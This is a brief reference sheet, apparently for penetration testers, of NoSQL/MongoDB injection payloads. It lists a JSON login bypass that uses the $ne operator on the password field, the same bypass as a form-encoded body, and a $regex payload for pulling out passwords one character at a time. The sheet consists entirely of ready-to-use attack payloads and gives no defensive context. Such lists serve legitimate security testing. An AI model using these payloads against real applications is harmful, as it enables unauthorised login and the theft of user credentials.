# NoSQL / MongoDB Injection Reference
Tags: NoSQL, MongoDB, NoSQLi, injection, login bypass, regex

## Login Bypass (JSON)
- `{"username":"admin","password":{"$ne":""}}`

## Form Body
- `username=admin&password[$ne]=x`

## Extract Users
- `password[$regex]=^a` (iterate characters)
